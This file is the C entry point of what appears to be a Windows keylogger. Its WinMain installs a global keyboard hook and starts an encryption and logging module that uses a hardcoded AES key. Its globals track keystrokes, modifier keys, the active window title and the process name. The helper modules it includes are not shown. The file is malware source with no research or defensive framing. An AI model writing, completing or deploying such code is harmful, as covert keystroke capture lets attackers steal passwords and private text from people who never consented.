#include <windows.h>
#include <stdio.h>
#include "../includes/config.h"
#include "../includes/crypto.h"
#include "../includes/logger.h"
#include "../includes/keyboard.h"
#include "../includes/utils.h"

const BYTE ENCRYPTION_KEY[AES_KEY_SIZE] = {
    0x2b, 0x7e, 0x15, 0x16, 0x28, 0xae, 0xd2, 0xa6,
    0xab, 0xf7, 0x15, 0x88, 0x09, 0xcf, 0x4f, 0x3c,
    0x76, 0x2e, 0x71, 0x60, 0xf3, 0x8b, 0x4d, 0xa5,
    0x6a, 0x78, 0x4d, 0x90, 0x45, 0x19, 0x0c, 0xfe
};

HHOOK g_hKeyHook = NULL;
HWND g_hWnd = NULL;
char g_keyBuffer[BUFFER_SIZE] = {0};
int g_bufferIndex = 0;
time_t g_lastKeypressTime = 0;
time_t g_intervalStartTime = 0;
struct tm g_intervalStartStruct = {0};
char g_executablePath[MAX_PATH] = {0};
BOOL g_shiftPressed = FALSE;
BOOL g_ctrlPressed = FALSE;
BOOL g_altPressed = FALSE;
BOOL g_winPressed = FALSE;
char g_currentWindowTitle[MAX_WINDOW_TITLE] = "";
char g_currentProcessName[MAX_PROCESS_NAME] = "";
HWND g_lastActiveWindow = NULL;

int WINAPI WinMain(HINSTANCE hInstance, HINSTANCE hPrevInstance, LPSTR lpCmdLine, int nCmdShow) {
    
    (void)hPrevInstance;
    (void)lpCmdLine;
    (void)nCmdShow;

    GetModuleFileNameA(NULL, g_executablePath, MAX_PATH);

    if (!Crypto_Init()) {
        return 1;
    }
    
    if (!Logger_Init()) {
        Crypto_Cleanup();
        return 1;
    }

    if (!Keyboard_InstallHook(hInstance)) {
        Logger_Close();
        Crypto_Cleanup();
        return 1;
    }

    MSG msg;
    while (GetMessage(&msg, NULL, 0, 0)) {
        TranslateMessage(&msg);
        DispatchMessage(&msg);
    }
    
    Keyboard_UninstallHook();
    Logger_WriteBuffer();
    Logger_Close();
    Crypto_Cleanup();
    
    return (int)msg.wParam;
}